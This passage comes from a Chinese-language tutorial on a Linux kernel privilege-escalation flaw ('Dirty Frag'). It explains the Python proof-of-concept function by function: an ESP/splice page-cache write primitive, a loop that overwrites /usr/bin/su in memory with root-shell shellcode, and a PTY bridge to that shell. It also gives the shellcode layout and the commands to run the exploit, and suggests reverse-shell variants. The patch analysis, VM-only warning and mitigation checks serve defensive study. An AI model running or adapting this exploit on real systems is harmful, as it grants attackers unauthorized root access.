* SPI 必须用大端序
* ESN 标志（`XFRM_STATE_ESN`）必须设置，否则 `seq_hi` 不会被处理
* `replay_window` 不能为 0（至少设为 1）

### 4.4 `_do_write()` (第 210-228 行): 单次 4 字节写入

```python
def _do_write(path, offset, spi):
    # 创建收发套接字
    sk_r = socket.socket(AF_INET, SOCK_DGRAM, 0)
    sk_r.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sk_r.bind(("127.0.0.1", ENC_PORT))                    # 绑定端口 4500
    sk_r.setsockopt(IPPROTO_UDP, UDP_ENCAP,
                    struct.pack('<I', UDP_ENCAP_ESPINUDP)) # UDP 封装为 ESP

    sk_s = socket.socket(AF_INET, SOCK_DGRAM, 0)
    sk_s.connect(("127.0.0.1", ENC_PORT))

    # 打开目标文件
    fd = os.open(path, os.O_RDONLY)
    r, w = os.pipe()

    # 构造 ESP 包头 + 文件数据
    hdr = struct.pack('>II', spi, SEQ_VAL) + b'\xCC' * 16  # 24 字节包头
    os.write(w, hdr)                                        # 写入包头到管道
    _raw_splice(fd, offset, w, None, 16, 0)                 # splice 文件到管道

    # splice 管道到 socket（触发 MSG_SPLICE_PAGES）
    try:
        _raw_splice(r, None, sk_s.fileno(), None, 40, 0)
    except OSError:
        pass                                                # 可能报错，没关系

    time.sleep(0.15)                                        # 等待内核处理完成
    os.close(fd); os.close(r); os.close(w)
    sk_s.close(); sk_r.close()
    return True
```

**为什么 `time.sleep(0.15)`？** splice 操作是异步的。数据从用户空间发送到内核后，ESP 解密可能还没完成就返回了。150ms 的等待确保内核有足够时间完成整个解密和写入流程。C 版本使用 `usleep(150000)` 做同样的事情。

**为什么 `_raw_splice(r, ..., 40, 0)` 可能抛异常？** 因为内核在处理伪造的 ESP 包时可能会设置错误状态，导致 splice 返回错误。但这没关系，写入操作在 splice 返回之前就已经完成了。所以用 `try/except` 静默忽略即可。

**对应 C 版本**：exp.c 第 242-295 行的 `do_one_write()`。

### 4.5 `_corrupt_su()` (第 230-244 行): 48 次写入循环

```python
def _corrupt_su():
    _setup_userns()                          # 阶段 1: 创建命名空间
    time.sleep(0.1)
    # 阶段 2: 注册 48 个 SA
    for i in range(PAYLOAD_LEN // 4):       # 48 次
        spi = 0xDEADBE10 + i
        sq = ((SHELL_ELF[i*4] << 24) |      # shellcode 的第 i 个 4 字节
              (SHELL_ELF[i*4+1] << 16) |     # 转为大端序整数
              (SHELL_ELF[i*4+2] << 8) |
              SHELL_ELF[i*4+3])
        if not _add_xfrm_sa(spi, sq):
            return False
    # 阶段 4+5: 48 次写入
    for i in range(PAYLOAD_LEN // 4):
        if not _do_write(TARGET_SU, PATCH_OFFSET + i * 4, 0xDEADBE10 + i):
            return False
    return True
```

注意两个循环是分开的：先注册所有 48 个 SA，再执行 48 次写入。这是因为每次 `_do_write()` 都会创建和关闭 UDP 套接字，而 SA 注册是全局的，只需要做一次。

**对应 C 版本**：exp.c 第 298-319 行。

### 4.6 `su_lpe_main()` (第 246-256 行): fork + 验证

```python
def su_lpe_main():
    pid = os.fork()                         # fork 子进程
    if pid == 0:
        os._exit(0 if _corrupt_su() else 2) # 子进程: 执行 exploit
    _, st = os.waitpid(pid, 0)              # 等待子进程结束
    if os.WEXITSTATUS(st) != 0:
        return False
    # 验证：读取 su 入口点处的前 2 字节
    fd = os.open(TARGET_SU, os.O_RDONLY)
    got = os.pread(fd, 2, ENTRY_OFFSET)     # ENTRY_OFFSET = 0x78
    os.close(fd)
    return got == bytes([0x31, 0xFF])        # shellcode 首条指令: xor edi, edi
```

**为什么用 fork？** 因为 `unshare()` 会改变当前进程的命名空间。exploit 需要在新命名空间中执行攻击，但在原始命名空间中执行最终的 `su`（因为页缓存是共享的）。fork 之后，子进程进入新命名空间做攻击，父进程保持不变，等待子进程完成后验证并执行 `su`。

`ENTRY_OFFSET = 0x78` 是 shellcode 在 ELF 文件中的偏移。192 字节的 ELF 结构：前 64 字节是 ELF 头，接着 56 字节是 Program Header，0x78 开始是实际的机器码。第一条指令 `0x31 0xFF` 对应 `xor edi, edi`。

**对应 C 版本**：exp.c 第 1692-1707 行。

### 4.7 `_su_patched()` (第 260-265 行): 验证函数

```python
def _su_patched():
    try:
        fd = os.open("/usr/bin/su", os.O_RDONLY)
        got = os.pread(fd, 8, 0x78)        # 读取入口点处的 8 字节
        os.close(fd)
        return got == SU_MARKER             # 与预期的 shellcode 头部比较
    except OSError:
        return False
```

`SU_MARKER = bytes([0x31, 0xff, 0x31, 0xf6, 0x31, 0xc0, 0xb0, 0x6a])` 是 shellcode 的前 8 字节，对应：

```asm
xor edi, edi      ; 0x31 0xFF  → rdi = 0 (setgid 的参数)
xor esi, esi      ; 0x31 0xF6  → rsi = 0
xor eax, eax      ; 0x31 0xC0  → eax = 0
mov al, 0x6a      ; 0xB0 0x6A  → eax = 106 (setgid 系统调用号)
```

如果这 8 字节匹配，说明 shellcode 已经成功写入页缓存。

**对应 C 版本**：exp.c 第 1692-1707 行的验证逻辑。

### 4.8 `_run_pty()` (第 267-367 行): PTY 桥接到 root shell

这是 PoC 的最后一个函数，也是最长的（约 100 行）。它创建一个 PTY（伪终端），在其中执行 `su`，然后将 PTY 的输入输出桥接到当前终端。

```python
def _run_pty():
    master, slave = pty.openpty()                   # 创建 PTY 对
    # ... 设置终端窗口大小 ...
    pid = os.fork()
    if pid == 0:
        # 子进程: 在 PTY slave 端执行 su
        os.close(master)
        os.setsid()                                 # 创建新会话
        sf = os.open(os.ttyname(slave), os.O_RDWR)
        os.close(slave)
        fcntl.ioctl(sf, termios.TIOCSCTTY, 0)       # 设置控制终端
        os.dup2(sf, 0); os.dup2(sf, 1); os.dup2(sf, 2)  # 重定向 stdio
        for p in ("/bin/su","/usr/bin/su",...):
            try: os.execv(p, ["su", "-"])
            except FileNotFoundError: continue
    # 父进程: 桥接终端 IO
    os.close(slave)
    saved = termios.tcgetattr(sys.stdin.fileno())
    tty.setraw(sys.stdin.fileno())                  # 原始模式
    # ... select 循环: 在 stdin 和 master 之间转发数据 ...
```

**为什么需要 PTY？** `su` 程序会检测它是否在一个真正的终端上运行（通过 `isatty()`）。如果不在终端上运行，`su` 的行为可能不同（比如不显示密码提示）。PTY 提供了一个"看起来像真正终端"的环境。

**密码提示处理**：shellcode 版本的 `su` 不需要密码（因为整个二进制都被替换成了直接执行 `setuid(0)` + `execve("/bin/sh")` 的代码），所以密码处理逻辑在这里主要是防御性编程：

```python
if not pw_sent and len(data) < 4096:
    if b'Password' in data or b'password' in data:
        os.write(master, b'\n')                     # 自动发送空行
        pw_sent = True
```

**对应 C 版本**：exp.c 第 1555-1647 行的 `run_pty()`。

---

## 第五章：为什么补丁有效

### 上游补丁

ESP 变体的修复非常简洁，只加了一个条件：

```diff
--- a/net/ipv4/esp4.c
+++ b/net/ipv4/esp4.c
- } else if (!skb_has_frag_list(skb)) {
+ } else if (!skb_has_frag_list(skb) &&
+            !skb_has_shared_frag(skb)) {
```

同样的修改也应用到了 `esp6.c`。

### `skb_has_shared_frag()` 检查了什么

`skb_has_shared_frag()` 函数遍历 skb 的所有 frag 槽位，检查每个 frag 页面的引用计数是否大于 1。如果某个页面的引用计数大于 1，说明这个页面被其他地方共享了（比如被页缓存引用着）。

```c
// 简化的 skb_has_shared_frag() 逻辑
bool skb_has_shared_frag(const struct sk_buff *skb)
{
    for (i = 0; i < skb_shinfo(skb)->nr_frags; i++) {
        if (page_count(skb_frag_page(&skb_shinfo(skb)->frags[i])) > 1)
            return true;    // 页面被共享了！
    }
    return false;
}
```

来自 splice 的页缓存页面，其引用计数一定大于 1（因为页缓存本身持有一个引用，skb frag 又持有一个引用）。所以 `skb_has_shared_frag()` 会返回 `true`。

### 为什么这个检查能阻止攻击

当 `skb_has_shared_frag()` 返回 `true` 时，补丁后的代码不再跳过 `skb_cow_data()`。这意味着内核会为加密操作创建一份独立的副本。加密的写入操作发生在副本上，不会影响原始的页缓存页面。

```
补丁前:
  skb frag → [页缓存页面]
               │
               │ skip_cow → 直接在页缓存上加密 → 页缓存被修改 ✗

补丁后:
  skb frag → [页缓存页面] (引用计数 > 1 → 检测到共享)
               │
               │ skb_cow_data() → 创建副本
               ▼
  skb frag → [副本页面]
               │
               │ 在副本上加密 → 页缓存不受影响 ✓
```

### 攻击者还有绕过可能吗？

没有。这是一个正确的修复。

`skb_has_shared_frag()` 检查的是页面的引用计数，这是内核内存管理子系统维护的核心数据，攻击者无法从用户空间伪造或修改。只要页面来自页缓存（通过 splice），它的引用计数就必然大于 1。要绕过这个检查，攻击者需要：
1. 创建一个引用计数为 1 的 frag 页面，同时这个页面恰好是页缓存的一部分。这在逻辑上是不可能的，因为页缓存本身就会持有一个引用。
2. 在 splice 路径中找到一种方法让页面引用计数降为 1。这同样不可能，因为 splice 操作会增加引用计数。

所以这个补丁从根本上阻断了"通过 splice 将页缓存页面植入 skb frag，然后通过加密操作修改页缓存"这条攻击路径。

---

## 第六章：动手实验建议

如果你想亲手验证和理解这个漏洞，以下是一些建议。

### 安全环境搭建

**绝对不要在生产环境或你不拥有的系统上运行 exploit。** 建议搭建一个隔离的虚拟机：

1. 安装 Kali Linux 或 Ubuntu 22.04/24.04 虚拟机（VMware/VirtualBox 均可）
2. 确认内核版本受影响：`uname -r`（6.x 内核通常受影响）
3. 在虚拟机中克隆仓库：`git clone <repo-url>`
4. 准备 Python 3.10+：`python3 --version`

### 调试技巧

**verbose 模式**：

```bash
DIRTYFRAG_VERBOSE=1 python3 poc/dirty_frag_exp.py -v
```

这会输出详细的调试信息，包括 SA 注册的请求/响应、每次写入的状态等。

**strace 追踪**：

```bash
strace -f -e trace=splice,unshare,socket,bind,setsockopt python3 poc/dirty_frag_exp.py 2>&1 | head -200
```

可以看到 `unshare`、`socket`（netlink 和 UDP）、`splice` 等关键系统调用的参数和返回值。

**dmesg 观察**：

```bash
sudo dmesg -w | grep -iE "esp|xfrm|udp"
```

在另一个终端运行 exploit，可以看到内核关于 ESP 处理的日志信息（如果有错误的话）。

### 观察页缓存

**查看文件的页缓存状态**：

```c
// 使用 fincore 工具（来自 util-linux）
sudo fincore /usr/bin/su
```

这会显示 `/usr/bin/su` 有多少页面在页缓存中。

**通过 /proc/PID/maps**：

```bash
# 先运行一个程序打开目标文件
python3 -c "import os; f=os.open('/usr/bin/su',os.O_RDONLY); input('press enter...')"
# 在另一个终端
cat /proc/$(pgrep -f "press enter")/maps
```

这会显示进程的内存映射，但不直接显示页缓存信息。更直接的方式是使用 `vmtouch` 工具：

```bash
# 安装 vmtouch
sudo apt install vmtouch    # Debian/Ubuntu
# 查看文件有多少在页缓存中
vmtouch /usr/bin/su
```

**exploit 前后对比**：

```bash
# exploit 前
sha256sum /usr/bin/su
vmtouch /usr/bin/su

# 运行 exploit
python3 poc/dirty_frag_exp.py

# exploit 后（在页缓存未被回收前）
sha256sum /usr/bin/su          # 磁盘上的哈希不变
sudo sh -c 'echo 3 > /proc/sys/vm/drop_caches'  # 清除页缓存
sha256sum /usr/bin/su          # 清除后恢复原值
```

注意：`sha256sum` 读取文件时可能从页缓存获取数据（如果页缓存中还保留着被篡改的内容），所以你可能会看到哈希值变化。清除页缓存后重新读取，哈希会恢复原值，因为磁盘上的文件没有被修改。

### 验证缓解措施

使用 `check_vulnerable.py` 检查系统状态：

```bash
python3 poc/check_vulnerable.py
```

这个脚本会检查：
* esp4/esp6/rxrpc 模块是否已加载或可加载
* 用户命名空间是否可用
* 目标文件（`/usr/bin/su`）是否可读

应用缓解后再次运行：

```bash
# 应用缓解
sudo bash poc/mitigate.sh

# 验证
python3 poc/check_vulnerable.py
# Exit code 1 表示已保护
```

---

## 附录：192 字节 ELF shellcode 结构

这是 PoC 嵌入的 shellcode 的完整结构，供参考：

```
偏移      大小     内容
──────────────────────────────────────────
0x00      64B     ELF64 头部
                   魔数: 7f 45 4c 46
                   类型: ET_EXEC (可执行)
                   架构: EM_X86_64
                   入口点: 0x400078

0x40      56B     Program Header (PT_LOAD)
                   权限: PF_R | PF_X
                   虚拟地址: 0x400000
                   文件/内存大小: 0xB8

0x78      40B     机器码
                   setgid(0)     syscall 106
                   setuid(0)     syscall 105
                   setgroups(0)  syscall 116
                   execve("/bin/sh", NULL, envp)
                   envp = ["TERM=xterm", NULL]

0xA0      24B     字符串常量
                   "TERM=xterm\0"
                   "/bin/sh\0"
```

总大小：64 + 56 + 40 + 24 = 184 字节，填充到 192 字节（`PAYLOAD_LEN = 192`）。

---

## 下一步

恭喜你读到了这里！如果你已经理解了这篇指南的内容，可以继续深入学习：

* **[exploit-walkthrough.md](exploit-walkthrough.md)**：完整的技术分析，包括 RxRPC 变体、fcrypt 暴力破解、链式密文校正等进阶内容
* **[analysis-report.md](analysis-report.md)**：安全分析报告，包括影响范围、修复方案、检测与监控
* **C 版本 PoC ([exp.c](../poc/exp.c))**：1951 行的完整实现，包含 ESP 和 RxRPC 两条路径
* **[dirtyfrag.io](https://dirtyfrag.io)**：官方漏洞页面

如果你想动手修改 Python PoC，一些有趣的实验方向：

* 修改 `SHELL_ELF` 为不同的 shellcode（比如反弹 shell）
* 修改目标文件（比如从 `/usr/bin/su` 改为 `/usr/bin/chsh`）
* 调整 `PAYLOAD_LEN` 和写入偏移，理解不同的覆盖范围
* 在 verbose 模式下观察每次 SA 注册和写入的详细输出

祝研究愉快，安全第一。
